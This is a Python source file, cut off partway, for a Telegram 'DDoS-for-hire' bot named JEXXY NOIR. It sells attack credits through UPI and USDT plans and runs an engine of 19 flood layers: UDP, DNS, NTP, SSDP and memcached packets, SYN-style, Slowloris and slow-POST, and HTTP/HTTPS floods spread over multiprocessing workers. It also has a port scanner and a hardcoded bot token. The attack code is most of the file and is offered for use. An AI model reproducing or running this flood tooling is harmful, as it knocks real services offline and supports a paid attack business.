#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
  J E X X Y   A L L - I N - O N E   B O T        v10.0   "JEXXY NOIR ULTRA"
================================================================================
  Developer / Owner : JEXXY  (aap hi ho, boss)
  Engine            : all-in-one DDOS + Telegram Rich Message bot

  Isme kya kya hai (sab kuch ek hi file me):
    1.  Bot API 10.x "Rich Messages"  -> sendRichMessage + Rich HTML
        - <tg-slideshow> swipeable carousel (dots ke saath)
        - <blockquote> / <blockquote expandable> styled quotes  (credit/cite)
        - <h1>..<h6>, <b>, <code>, <tg-emoji>
        - <tg-button-row>  in-message coloured buttons (primary/success/danger)
        - Classic inline keyboard fallback (style= bhi) for purane clients
        - Har flow ka plain sendMessage fallback (Web / old app ke liye)
    2.  Attack Engine A  (Python, zero dependency)
        - 19 layers: UDP_FAST/MULTI/RANDPORT/DNS/NTP/SSDP/MEMCACHED
                     TCP_SYNISH/BURST/SLOWLORIS/SLOWPOST/KEEPALIVE
                     HTTP_PIPELINE/GET/POST/HTTPS/CACHE_BUST/RANGE/HEADER_RAND
        - multiprocessing 4 process x 24 workers/layer, live pps meter
    3.  Attack Engine B  (Telegram Voice Chat / VC MASSACRE)
        - VoiceUDP_RAW / STUN / RTP / BURST / TCP_FALLBACK
        - port range 50000-50100 (Telegram voice DCs)
    4.  Attack Engine C  (Node.js "C2 / Phoenix" bridge - optional)
        - Agar usi folder me c2/ (methods/*.js, phoenix/*.js) ho to
          Kill / Phoenix / Exorcist / Blaze / Ultimate / Exercist methods
          node se fire hote hain. Nahi bhi ho to bot chalta rahega.
    5.  Recon: DNS resolve, 9-port quick scan, host:port parser
    6.  Extras: SQLite users/cfg, per-user state, /flush, owner-only /set,
        reaction, welcome video, live edit streaming, auto-restart polling
    7.  CREDITS + PLANS + PAYMENT VERIFY + ADMIN PANEL  (v10)
          - naye user ko 5 free credits, refer karne pe +6
          - /plans (INR + USDT), /buy, /pay  ->  screenshot + TXN/UTR
          - admin /admin  ->  pending list, approve/reject, add/deduct,
            broadcast, users list, stats, config dump
          - /owner kisi bhi admin ko access deta hai (uid add/remove)
    8.  Slash commands se kaamna bhi aasan:
          /start /help /video /attack <target> [port] [seconds] [layer-set]
          /vc <ip> [port] [seconds] /node <method> <url> <sec> <rate> <threads>
          /stop /status /owner /dev /devs
================================================================================
  INSTALL :  pip install pyTelegramBotAPI
  RUN     :  python jexxy_allinone_bot.py
  (Node engine ke liye alag se `node` + usi dir me c2/ folder chahiye)
================================================================================
"""

import os, sys, re, time, json, random, socket, struct, threading, sqlite3, subprocess
import multiprocessing as mp
from urllib.request import Request, urlopen
from urllib.parse import urlencode, urlparse

HERE = os.path.dirname(os.path.abspath(__file__))

# ------------------------------------------------------------------------------
#  0. CONFIG  (sab yahi -> aap apna token / id bhar lo)
# ------------------------------------------------------------------------------
BOT_TOKEN   = os.environ.get("BOT_TOKEN", "9100681069:AAH2zcil3DeLU2rh94Uw6vgDXXLxR69G7vc")
ADMIN_ID    = int(os.environ.get("ADMIN_ID", "9043325154"))
_OWNER_ENV  = os.environ.get("OWNER_IDS", os.environ.get("OWNER_ID", "9043325154"))
OWNER_IDS   = {int(x) for x in _OWNER_ENV.replace(",", " ").split() if x.strip().isdigit()}
OWNER       = os.environ.get("OWNER", "@jexxy")
DEV         = os.environ.get("DEV", "JEXXY")
BOT_NAME    = "J E X X Y   N O I R"
DB_PATH     = os.path.join(HERE, "jexxy.db")

WORKERS_PER_LAYER = 24          # per-layer thread count
ATTACK_PROCESSES  = 4           # mp.process count for python engine
MAX_DURATION      = 600         # seconds cap
C2_DIR            = os.path.join(HERE, "c2")   # optional node methods dir

# ----- CREDITS / PLANS / PAYMENT (v10) ---------------------------------------
FREE_CREDITS       = 5          # naya user
REF_BONUS          = 6          # refer karne pe
REF_JOIN_BONUS     = 2          # jise invite kiya (optional, 0 = off)
COST_ATTACK        = 2          # per attack
COST_VC            = 3          # per VC massacre
COST_NODE          = 2          # per node attack

# Welcome video — apna link / file_id / path yahan daal do
WELCOME_VIDEO     = os.environ.get("WELCOME_VIDEO", "https://t.me/JEXXYNOIRMYATTITUDE/33")
WELCOME_CAPTION   = os.environ.get("WELCOME_CAPTION", "⚡ <b>Welcome to JEXXY NOIR</b> ⚡\n<code>Loading complete… system armed.</code>")

# Payment
UPI_ID            = os.environ.get("UPI_ID", "jeet1212@fam")
BINANCE_UID       = os.environ.get("BINANCE_UID", "1291435470")
INR_PER_USDT      = 90           # approx rate (display ke liye)
SUPPORT_USER      = os.environ.get("SUPPORT_USER", "jexxy")

# Plan table: key -> (title, inr, usdt, credits, extra_note)
PLANS = {
    "s1": ("STARTER",   99,   1.5,  15,  "15 credits"),
    "s2": ("PRO",       299,  3.5,  50,  "50 credits"),
    "s3": ("ELITE",     599,  6.8,  120, "120 credits"),
    "s4": ("ULTIMATE",  1099, 12.5, 250, "250 credits"),
}

# ----- Rich messages ko enable karna hai? (Bot API 10.1+ chahiye) ------------
USE_RICH      = True
USE_INLINE_BTNS = True          # <tg-button-row> in-message buttons (10.3)

# ----- Telegram Voice Chat port window (VC MASSACRE) ------------------------
VC_PORTS  = list(range(50000, 50101))

PORTS = [80, 443, 8080, 8443, 21, 22, 25, 53, 3306, 3389]
LAYER_SETS = ["Kill", "Phoenix", "Exorcist", "Blaze", "Ultimate", "Exercist"]

# ==============================================================================
#  1. BOT LIB LOAD (auto install)
# ==============================================================================
LIBS = os.path.join(HERE, "libs")
if LIBS not in sys.path:
    sys.path.insert(0, LIBS)
try:
    import telebot
    from telebot import types
except ImportError:
    os.makedirs(LIBS, exist_ok=True)
    subprocess.check_call([sys.executable, "-m", "pip", "install",
                           "--target", LIBS, "--no-warn-script-location",
                           "pyTelegramBotAPI"])
    sys.path.insert(0, LIBS)
    import telebot
    from telebot import types

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True)

# ==============================================================================
#  2. SQLITE  (users + cfg)
# ==============================================================================
SCHEMA = """
CREATE TABLE IF NOT EXISTS users(uid INTEGER PRIMARY KEY, uname TEXT, ts INTEGER,
  hits INTEGER DEFAULT 0, credits INTEGER DEFAULT 0, ref_by INTEGER DEFAULT 0,
  ref_count INTEGER DEFAULT 0, spent INTEGER DEFAULT 0, welcomed INTEGER DEFAULT 0);
CREATE TABLE IF NOT EXISTS admins(uid INTEGER PRIMARY KEY, ts INTEGER);
CREATE TABLE IF NOT EXISTS orders(oid INTEGER PRIMARY KEY AUTOINCREMENT,
  uid INTEGER, uname TEXT, plan TEXT, amount INTEGER, method TEXT,
  txn TEXT, ss TEXT, status TEXT DEFAULT 'pending', ts INTEGER,
  decided_by INTEGER, decided_ts INTEGER);
CREATE TABLE IF NOT EXISTS cfg(k TEXT PRIMARY KEY, v TEXT);
CREATE TABLE IF NOT EXISTS refs(referee INTEGER PRIMARY KEY, referrer INTEGER, bonus_paid INTEGER DEFAULT 0);
"""
def _init_db():
    c = sqlite3.connect(DB_PATH); c.executescript(SCHEMA); c.commit(); c.close()
_init_db()

def db(): return sqlite3.connect(DB_PATH, check_same_thread=False, timeout=10)
DB = db()
def _migrate():
    DB = db()
    cols = [r[1] for r in DB.execute("PRAGMA table_info(users)")]
    for col, ddl in [("credits","INTEGER DEFAULT 0"), ("ref_by","INTEGER DEFAULT 0"),
                     ("ref_count","INTEGER DEFAULT 0"), ("spent","INTEGER DEFAULT 0"),
                     ("welcomed","INTEGER DEFAULT 0")]:
        if col not in cols:
            try: DB.execute("ALTER TABLE users ADD COLUMN %s %s" % (col, ddl))
            except Exception: pass
    DB.commit(); DB.close()
_migrate()

def cfg_get(k, d=None):
    c = db(); r = c.execute("SELECT v FROM cfg WHERE k=?", (k,)).fetchone(); c.close()
    return r[0] if r else d

def cfg_set(k, v):
    c = db(); c.execute("INSERT OR REPLACE INTO cfg VALUES(?,?)", (k, str(v))); c.commit(); c.close()

def user_touch(uid, uname, ref_by=0):
    c = db()
    c.execute("INSERT INTO users(uid,uname,ts,credits) VALUES(?,?,?,?) "
              "ON CONFLICT(uid) DO UPDATE SET uname=excluded.uname, ts=excluded.ts",
              (uid, uname or "", int(time.time()), FREE_CREDITS))
    if ref_by and ref_by != uid:
        try:
            row = c.execute("SELECT ref_by FROM users WHERE uid=?", (uid,)).fetchone()
            if row is not None and (row[0] or 0) == 0:
                exists = c.execute("SELECT 1 FROM refs WHERE referee=?", (uid,)).fetchone()
                if not exists:
                    c.execute("UPDATE users SET ref_by=?, credits=credits+? WHERE uid=?",
                              (ref_by, REF_JOIN_BONUS, uid))
                    c.execute("UPDATE users SET ref_count=ref_count+1 WHERE uid=?", (ref_by,))
                    c.execute("INSERT OR REPLACE INTO refs(referee,referrer,bonus_paid) VALUES(?,?,0)",
                              (uid, ref_by))
        except Exception:
            pass
    c.commit(); c.close()

def credits_of(uid):
    c = db(); r = c.execute("SELECT credits FROM users WHERE uid=?", (uid,)).fetchone(); c.close()
    return int(r[0]) if r and r[0] is not None else 0

def add_credits(uid, n):
    c = db(); c.execute("UPDATE users SET credits=credits+? WHERE uid=?", (int(n), uid)); c.commit(); c.close()
    return credits_of(uid)

def spend_credits(uid, n):
    """True if charged, False if not enough."""
    c = db()
    cur = c.execute("SELECT credits FROM users WHERE uid=?", (uid,)).fetchone()
    bal = int(cur[0]) if cur and cur[0] is not None else 0
    if bal < n:
        c.close(); return False
    c.execute("UPDATE users SET credits=credits-?, spent=spent+? WHERE uid=?", (n, n, uid))
    c.commit(); c.close(); return True

def is_owner(uid): return int(uid) in OWNER_IDS
def is_admin(uid):
    if is_owner(uid): return True
    c = db(); r = c.execute("SELECT 1 FROM admins WHERE uid=?", (int(uid),)).fetchone(); c.close()
    return bool(r)
def admin_list():
    c = db(); r = c.execute("SELECT uid, ts FROM admins ORDER BY ts").fetchall(); c.close(); return r
def add_admin(uid):
    c = db(); c.execute("INSERT OR REPLACE INTO admins(uid,ts) VALUES(?,?)", (int(uid), int(time.time()))); c.commit(); c.close()
def del_admin(uid):
    c = db(); c.execute("DELETE FROM admins WHERE uid=?", (int(uid),)); c.commit(); c.close()

_ME_CACHE = {"u": None}
def BOT_NAME_ME():
    if _ME_CACHE["u"]:
        return _ME_CACHE["u"]
    try:
        r = _api("getMe", {})
        if r.get("ok"):
            _ME_CACHE["u"] = r["result"]["username"]
            return _ME_CACHE["u"]
    except Exception:
        pass
    return "jexxy_noir_bot"

def stat_users():
    c = db(); r = c.execute("SELECT COUNT(*), COALESCE(SUM(credits),0), COALESCE(SUM(spent),0) FROM users").fetchone(); c.close()
    return (r[0], int(r[1]), int(r[2])) if r else (0,0,0)

def stat_orders(status=None):
    c = db()
    if status:
        r = c.execute("SELECT COUNT(*), COALESCE(SUM(amount),0) FROM orders WHERE status=?", (status,)).fetchone()
    else:
        r = c.execute("SELECT COUNT(*), COALESCE(SUM(amount),0) FROM orders WHERE status='approved'").fetchone()
    c.close()
    return (r[0], int(r[1])) if r else (0,0)

def _ts(t=None):
    import datetime
    return datetime.datetime.fromtimestamp(t or time.time()).strftime("%d-%m-%Y %H:%M")

def user_hit(uid):
    c = db(); c.execute("UPDATE users SET hits=hits+1 WHERE uid=?", (uid,)); c.commit(); c.close()

def count_users():
    c = db(); r = c.execute("SELECT COUNT(*) FROM users").fetchone(); c.close()
    return r[0] if r else 0

# ==============================================================================
#  3. TELEGRAM HELPERS  (rich message + fallback)
# ==============================================================================
_STATE = {}          # uid -> engine
_STATE_LOCK = threading.Lock()
_ANON_QUOTE = True   # har reply <blockquote> me (v10 UI rule)

def _plain(html: str) -> str:
    return re.sub(r"<[^>]+>", "", html or "")

def _wrap_quote(html):
    """Plain reply ke liye: agar already quote nahi to blockquote me daal do."""
    h = (html or "").strip()
    if not _ANON_QUOTE or not h:
        return h
    if "<blockquote" in h or "<tg-slideshow" in h or "<tg-button-row" in h:
        return h
    return "<blockquote>%s</blockquote>" % h

def react(m, emoji="🔥"):
    try:
        bot.set_message_reaction(m.chat.id, m.message_id,
                                 reaction=[types.ReactionTypeEmoji(emoji)])
    except Exception:
        pass

def _api(method, payload):
    """Raw Bot API call (rich messages ke liye, telebot support ke bharose nahi)."""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    req = Request(url, data=data, headers={"Content-Type": "application/json"})
    try:
        with urlopen(req, timeout=25) as r:
            return json.loads(r.read().decode("utf-8"))
    except Exception as e:
        return {"ok": False, "description": str(e)}

def _validate_rich_html(html: str) -> bool:
    if "<tg-button-row" in html and not USE_INLINE_BTNS:
        return False
    if "<tg-slideshow" in html:
        if html.count("<img") < 1:
            return False
    return len(html) <= 32000

def send_card(chat_id, html, kb=None, reply_to=None, plain_text=None, title=None, quoted=False):
    """Rich card pehle, phir classic sendMessage fallback. Returns Message.
    quoted=True -> rich HTML nahi (reply ke liye <blockquote> wahi jaisa chaho)."""
    html = html or ""
    if USE_RICH and not quoted and _validate_rich_html(html):
        payload = {"chat_id": chat_id, "rich_message": {"html": html}}
        if reply_to:
            payload["reply_parameters"] = {"message_id": reply_to}
        res = _api("sendRichMessage", payload)
        if res.get("ok"):
            return res
    # ---- fallback: normal HTML sendMessage (quoted look) ----
    body = plain_text or html
    body = _wrap_quote(body) if quoted else body
    kwargs = {"chat_id": chat_id, "parse_mode": "HTML",
              "text": body[:4000],
              "disable_web_page_preview": True}
    if kb is not None:
        kwargs["reply_markup"] = kb
    if reply_to is not None:
        kwargs["reply_to_message_id"] = reply_to
    try:
        return bot.send_message(**kwargs)
    except Exception:
        kwargs.pop("parse_mode", None)
        kwargs["text"] = _plain(plain_text or html)[:4000]
        try:
            return bot.send_message(**kwargs)
        except Exception:
            return None

def edit_card(chat_id, message_id, html):
    if USE_RICH and _validate_rich_html(html):
        res = _api("editMessageText", {"chat_id": chat_id, "message_id": message_id,
                                       "rich_message": {"html": html}})
        if res.get("ok"):
            return True
    try:
        bot.edit_message_text(_wrap_quote(html)[:4000], chat_id, message_id,
                              parse_mode="HTML", disable_web_page_preview=True)
        return True
    except Exception:
        return False

def q(text, m, kb=None):
    """Har bot reply QUOTE (blockquote) me — plain HTML, reply ke saath."""
    body = _wrap_quote(text)
    kw = {"parse_mode": "HTML", "disable_web_page_preview": True}
    if kb is not None:
        kw["reply_markup"] = kb
    try:
        return bot.reply_to(m, body, **kw)
    except Exception:
        try: return bot.send_message(m.chat.id, body, **kw)
        except Exception: return None

def _kb(rows):
    m = types.InlineKeyboardMarkup(row_width=3)
    valid = {"primary", "success", "danger"}
    for row in rows:
        btns = []
        for text, data, style in row:
            b = types.InlineKeyboardButton(text=text, callback_data=data)
            if style in valid:
                try: b.style = style
                except Exception: pass
            btns.append(b)
        try: m.row(*btns)
        except Exception: pass
    return m

def kb_main(uid=None):
    rows = [
        [("🚀 Attack", "start_atk", "primary")],
        [("💀 VC Massacre", "vc_menu", "danger"), ("⚡ Credits", "credits", "success")],
        [("🛒 Plans", "plans", "primary"), ("👥 Invite", "invite", "success")],
        [("📊 Status", "status", "success"), ("ℹ️ Help", "help", "primary")],
    ]
    if uid and (is_owner(uid) or is_admin(uid)):
        rows.append([("🛡 Admin Panel", "admin_open", "danger")])
    return _kb(rows)

def kb_plans():
    rows = []
    for k, (title, inr, usdt, cred, note) in PLANS.items():
        rows.append([("💎 %s · ₹%d / %.2f USDT · %d cr" % (title, inr, usdt, cred),
                      "buy_%s" % k, "primary")])
    rows.append([("🏠 Menu", "home", "success")])
    return _kb(rows)

def kb_pay(method, plan_key):
    return _kb([
        [("📸 Screenshot + TXN bhejo", "pay_send_%s_%s" % (method, plan_key), "success")],
        [("⬅️ Plans", "plans", "primary"), ("🏠 Menu", "home", "success")],
    ])

def kb_admin_menu():
    return _kb([
        [("⏳ Pending", "adm_pending", "danger"), ("👥 Users", "adm_users", "primary")],
        [("➕ Add credits", "adm_add", "success"), ("➖ Deduct", "adm_deduct", "primary")],
        [("📢 Broadcast", "adm_bc", "success"), ("📊 Stats", "adm_stats", "primary")],
        [("🏠 Menu", "home", "primary")],
    ])

def kb_admin_order(oid):
    return _kb([
        [("✅ Approve", "adm_ok_%d" % oid, "success"), ("❌ Reject", "adm_no_%d" % oid, "danger")],
    ])

def kb_ports(ip, host, ports):
    p = (ports or [80])[:10]
    rows = []
    for i in range(0, len(p), 4):
        rows.append([(str(port), f"p_{ip}_{port}_{host}",
                      "primary" if j % 2 == 0 else "success")
                     for j, port in enumerate(p[i:i+4])])
    rows.append([("✏️ Custom port", f"pc_{ip}_{host}", "danger")])
    return _kb(rows)

def kb_dur(ip, port, host):
    return _kb([
        [("30s", "d_30_%s_%d_%s" % (ip, port, host), "success"),
         ("60s", "d_60_%s_%d_%s" % (ip, port, host), "primary"),
         ("120s", "d_120_%s_%d_%s" % (ip, port, host), "primary")],
        [("180s", "d_180_%s_%d_%s" % (ip, port, host), "danger"),
         ("300s", "d_300_%s_%d_%s" % (ip, port, host), "danger"),
         ("600s", "d_600_%s_%d_%s" % (ip, port, host), "danger")],
    ])

def kb_layers(ip, port, host, dur):
    rows = []
    for i in range(0, len(LAYER_SETS), 2):
        rows.append([(s, "L_%s_%d_%d_%s" % (s, dur, port, ip), "success" if j == 0 else "danger")
                     for j, s in enumerate(LAYER_SETS[i:i+2])])
    return _kb(rows)

def kb_vc(ip, host):
    rows = [[(s, "vcs_%d_%s" % (s, ip), "success" if j == 0 else "danger")
             for j, s in enumerate([30, 60, 120, 300])]]
    rows.append([("✏️ Custom", "vcx_%s" % ip, "danger")])
    return _kb(rows)

# ==============================================================================
#  4. TARGET PARSING
# ==============================================================================
_IP_RE = re.compile(r"^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$")
_URL_RE = re.compile(r"^https?://", re.I)

def _is_ip(s):
    if not _IP_RE.match(s):
        return False
    try:
        socket.inet_aton(s); return True
    except OSError:
        return False

def resolve(text):
    """'example.com:8080' / 'https://x.com/path' / '1.2.3.4' -> (ip, host, port|None)"""
    raw = (text or "").strip()
    if not raw:
        return (None, "", None)
    body = re.sub(r"^https?://", "", raw, flags=re.I).split("/")[0]
    host, port = body, None
    if ":" in body and not _is_ip(body):
        host, _, p = body.rpartition(":")
        if p.isdigit():
            port = int(p)
    if _is_ip(host):
        return (host, host, port)
    try:
        return (socket.gethostbyname(host), host, port)
    except Exception:
        return (None, host, port)

def scan_ports(ip, timeout=0.5):
    out, lk = [], threading.Lock()
    def chk(p):
        s = socket.socket(); s.settimeout(timeout)
        try:
            if s.connect_ex((ip, p)) == 0:
                with lk: out.append(p)
        except Exception:
            pass
        finally:
            s.close()
    ts = [threading.Thread(target=chk, args=(p,), daemon=True) for p in PORTS]
    for t in ts: t.start()
    for t in ts: t.join(timeout + 0.3)
    return sorted(out)

# ==============================================================================
#  5. ATTACK ENGINE A — PYTHON LAYERS (19 layers)
# ==============================================================================
class Layer:
    name = "BASE"; proto = "tcp"; weight = 1.0
    def __init__(self, ip, port, url=None):
        self.ip, self.port, self.url = ip, port, url
        self.n = max(1, int(WORKERS_PER_LAYER * self.weight))
        self.running = True
        self.cnt = 0; self.err = 0; self.last = 0; self.pps = 0
        self.lock = threading.Lock()
    def _tick(self, n=1):
        with self.lock: self.cnt += n
    def _er(self):
        with self.lock: self.err += 1
    def setup(self): pass
    def loop(self): pass
    def _run(self):
        try: self.setup()
        except Exception: pass
        while self.running:
            try: self.loop()
            except Exception: self._er()
    def start(self, dur):
        for _ in range(self.n):
            threading.Thread(target=self._run, daemon=True, name=self.name).start()
        threading.Thread(target=self._meter, args=(dur,), daemon=True).start()
    def _meter(self, dur):
        t0 = time.time()
        while self.running and time.time() - t0 < dur:
            time.sleep(1)
            with self.lock:
                cur = self.cnt; self.pps = cur - self.last; self.last = cur
                if cur == self.last: pass
        self.running = False
        with self.lock: self.pps = 0

# ---------------- UDP family ----------------
class UDP_FAST(Layer):
    name = "UDP_FAST"; proto = "udp"; weight = 4.0
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.pay = os.urandom(1400)
    def loop(self):
        self.s.sendto(self.pay, (self.ip, self.port)); self._tick()

class UDP_FAST_MULTI(Layer):
    name = "UDP_MULTI"; proto = "udp"; weight = 4.0
    def setup(self):
        self.socks = [socket.socket(socket.AF_INET, socket.SOCK_DGRAM) for _ in range(4)]
        self.pay = os.urandom(random.randint(1000, 1472))
    def loop(self):
        for s in self.socks:
            try: s.sendto(self.pay, (self.ip, self.port)); self._tick()
            except Exception: self._er()

class UDP_RAND_PORT(Layer):
    name = "UDP_RANDPORT"; proto = "udp"; weight = 3.0
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.pay = os.urandom(1400)
    def loop(self):
        self.s.sendto(self.pay, (self.ip, random.randint(1, 65535))); self._tick()

class UDP_DNS(Layer):
    name = "UDP_DNS"; proto = "udp"; weight = 2.5
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    def loop(self):
        q = b"\x00\x00\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + \
            b"\x03www\x07example\x03com\x00\x00\x01\x00\x01"
        self.s.sendto(q, (self.ip, 53)); self._tick()

class UDP_NTP(Layer):
    name = "UDP_NTP"; proto = "udp"; weight = 2.5
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    def loop(self):
        self.s.sendto(b"\x1b" + b"\0" * 47, (self.ip, 123)); self._tick()

class UDP_SSDP(Layer):
    name = "UDP_SSDP"; proto = "udp"; weight = 2.0
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    def loop(self):
        msg = (b"M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
               b"MAN: \"ssdp:discover\"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n")
        self.s.sendto(msg, (self.ip, 1900)); self._tick()

class UDP_MEMCACHED(Layer):
    name = "UDP_MEMCACHED"; proto = "udp"; weight = 2.0
    def setup(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.pay = b"set x 0 0 1024\r\n" + b"A" * 1024 + b"\r\n"
    def loop(self):
        self.s.sendto(self.pay, (self.ip, 11211)); self._tick()

# ---------------- TCP family ----------------
class TCP_SYNISH(Layer):
    name = "TCP_SYNISH"; proto = "tcp"; weight = 3.0
    def setup(self):
        self.s = socket.socket(); self.s.setblocking(False)
    def loop(self):
        try: self.s.connect_ex((self.ip, self.port))
        except Exception: pass
        self._tick(); time.sleep(0.001)

class TCP_BURST(Layer):
    name = "TCP_BURST"; proto = "tcp"; weight = 3.0
    def loop(self):
        try:
            s = socket.socket(); s.settimeout(2)
            s.connect((self.ip, self.port))
            s.send(b"GET /" + os.urandom(8).hex().encode() + b" HTTP/1.1\r\nHost: x\r\n\r\n")
            s.close(); self._tick()
        except Exception: self._er()

class TCP_SLOWLORIS(Layer):
    name = "SLOWLORIS"; proto = "tcp"; weight = 1.5
    def setup(self): self.held = []
    def loop(self):
        try:
            s = socket.socket(); s.settimeout(5)
            s.connect((self.ip, self.port))
            s.send(b"GET / HTTP/1.1\r\nHost: %s\r\nX-a: b\r\n" % self.ip.encode())
            self.held.append(s); self._tick()
            if len(self.held) > 60:
                self.held.pop(0).close()
        except Exception: self._er()

class TCP_SLOWPOST(Layer):
    name = "SLOWPOST"; proto = "tcp"; weight = 1.5
    def loop(self):
        try:
            s = socket.socket(); s.settimeout(5)
            s.connect((self.ip, self.port))
            s.send(b"POST / HTTP/1.1\r\nHost: %s\r\nContent-Length: 999999\r\n\r\n" % self.ip.encode())
            time.sleep(0.2); s.close(); self._tick()
        except Exception: self._er()

class TCP_KEEPALIVE(Layer):
    name = "KEEPALIVE"; proto = "tcp"; weight = 1.5
    def setup(self): self.s = socket.socket()
    def loop(self):
        try:
            self.s.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            self.s.connect((self.ip, self.port)); self._tick(); time.sleep(0.05)
        except Exception: self._er()

# ---------------- HTTP family ----------------
def _build_get(host, path="/", extra=""):
    return ("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\n"
            "%sConnection: keep-alive\r\n\r\n" %
            (path, host, random.choice([
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                "Mozilla/5.0 (X11; Linux x86_64)",
                "curl/8.0"]) , extra)).encode()

class HTTP_GET(Layer):
    name = "HTTP_GET"; proto = "tcp"; weight = 3.0
    def setup(self):
        self.host = self.url.split("//")[-1].split("/")[0] if self.url else self.ip
    def loop(self):
        try:
            s = socket.socket(); s.settimeout(3)
            s.connect((self.ip, self.port))
            s.send(_build_get(self.host, "/?" + os.urandom(4).hex()))
            s.recv(256); s.close(); self._tick()
        except Exception: self._er()

class HTTP_PIPELINE(Layer):
    name = "PIPELINE"; proto = "tcp"; weight = 3.0
    def setup(self):
        self.host = self.url.split("//")[-1].split("/")[0] if self.url else self.ip
    def loop(self):
        try:
            s = socket.socket(); s.settimeout(3)
            s.connect((self.ip, self.port))
            s.send(_build_get(self.host) * 10)
            s.recv(512); s.close(); self._tick(10)
        except Exception: self._er()

class HTTP_POST(Layer):
    name = "HTTP_POST"; proto = "tcp"; weight = 2.5
    def setup(self):
        self.host = self.url.split("//")[-1].split("/")[0] if self.url else self.ip
    def loop(self):
        try:
            body = os.urandom(random.randint(64, 4096))
            head = ("POST / HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\n"
                    "Content-Type: application/octet-stream\r\n\r\n" % (self.host, len(body))).encode()
            s = socket.socket(); s.settimeout(3); s.connect((self.ip, self.port))
            s.send(head + body); s.recv(256); s.close(); self._tick()
        except Exception: self._er()

class HTTPS_FLOOD(Layer):
    name = "HTTPS_FLOOD"; proto = "tls"; weight = 2.5
    def setup(self):
        import ssl
        self.ctx = ssl.create_default_context(); self.ctx.check_hostname = False
        self.ctx.verify_mode = ssl.CERT_NONE
    def loop(self):
        try:
            s = socket.socket(); s.settimeout(4)
            s.connect((self.ip, self.port))
            ss = self.ctx.wrap_socket(s, server_hostname=self.ip)
            ss.send(_build_get(self.ip)); ss.recv(256); ss.close(); self._tick()
        except Exception: self._er()

class CACHE_BUST(Layer):
    name = "CACHE_BUST"; proto = "tcp"; weight = 2.5
    def setup(self):
        self.host = self.url.split("//")[-1].split("/")[0] if self.url else self.ip
    def loop(self):
        try:
            path = "/%s?cb=%d" % (os.urandom(3).hex(), random.randint(1, 2**31))
            s = socket.socket(); s.settimeout(3); s.connect((self.ip, self.port))
            s.send(_build_get(self.host, path)); s.recv(256); s.close(); self._tick()
        except Exception: self._er()

class RANGE_HEADER(Layer):
    name = "RANGE_HEADER"; proto = "tcp"; weight = 2.0
    def setup(self):
        self.host = self.url.split("//")[-1].split("/")[0] if self.url else self.ip
    def loop(self):
        try:
            h = "Range: bytes=0-%d\r\n" % random.randint(1000, 999999)
            s = socket.socket(); s.settimeout(3); s.connect((self.ip, self.port))
            s.send(_build_get(self.host, "/", h)); s.recv(256); s.close(); self._tick()
        except Exception: self._er()

class HEADER_RAND(Layer):
    name = "HEADER_RAND"; proto = "tcp"; weight = 2.0
    def setup(self):
        self.host = self.url.split("//")[-1].split("/")[0] if self.url else self.ip
    def loop(self):
        try:
            h = "X-Rand-%s: %s\r\n" % (os.urandom(3).hex(), os.urandom(4).hex())
            s = socket.socket(); s.settimeout(3); s.connect((self.ip, self.port))
            s.send(_build_get(self.host, "/", h)); s.recv(256); s.close(); self._tick()
        except Exception: self._er()

ALL_LAYERS = [
    UDP_FAST, UDP_FAST_MULTI, UDP_RAND_PORT, UDP_DNS, UDP_NTP, UDP_SSDP, UDP_MEMCACHED,
    TCP_SYNISH, TCP_BURST, TCP_SLOWLORIS, TCP_SLOWPOST, TCP_KEEPALIVE,
    HTTP_PIPELINE, HTTP_GET, HTTP_POST, HTTPS_FLOOD, CACHE_BUST, RANGE_HEADER, HEADER_RAND,
]

# ---------------- multicast engine ----------------
def _attack_proc(ip, port, url, dur, proc_idx, n_procs, ret_q, layers=None):
    pool = layers or ALL_LAYERS
    subset = pool[proc_idx::n_procs]
    layers = []
    for L in subset:
        l = L(ip, port, url); layers.append(l); l.start(dur)
    t0 = time.time()
    while time.time() - t0 < dur + 2:
        time.sleep(1)
        try:
            tot = sum(l.cnt for l in layers)
            pps = sum(l.pps for l in layers)
            err = sum(l.err for l in layers)
            ret_q.put((proc_idx, tot, pps, err))
        except Exception:
            pass
        if not any(l.running for l in layers):
            break
    try: ret_q.put((proc_idx, "done", 0, 0))
    except Exception: pass

class MultiEngine:
    def __init__(self, ip, port, url, dur):
        self.ip, self.port, self.url, self.dur = ip, port, url, dur
        self.t0 = time.time()
        self.q = mp.Queue()
        self.procs = []
        for i in range(ATTACK_PROCESSES):
            p = mp.Process(target=_attack_proc,
                           args=(ip, port, url, dur, i, ATTACK_PROCESSES, self.q, VC_LAYERS if url == "vc" else None),
                           daemon=True)
            p.start(); self.procs.append(p)
        self.snapshot = {i: [0, 0, 0] for i in range(ATTACK_PROCESSES)}
        self.finished = set()
        threading.Thread(target=self._reader, daemon=True).start()
    def _reader(self):
        while len(self.finished) < ATTACK_PROCESSES:
            try: idx, tot, pps, err = self.q.get(timeout=2)
            except Exception: continue
            if tot == "done": self.finished.add(idx)
            else: self.snapshot[idx] = [tot, pps, err]
    def elapsed(self): return time.time() - self.t0
    def totals(self):
        t = sum(v[0] for v in self.snapshot.values())
        p = sum(v[1] for v in self.snapshot.values())
        e = sum(v[2] for v in self.snapshot.values())
        return t, p, e
    def alive(self):
        return any(p.is_alive() for p in self.procs) or len(self.finished) < ATTACK_PROCESSES
    def stop(self):
        for p in self.procs:
            try: p.terminate()
            except Exception: pass
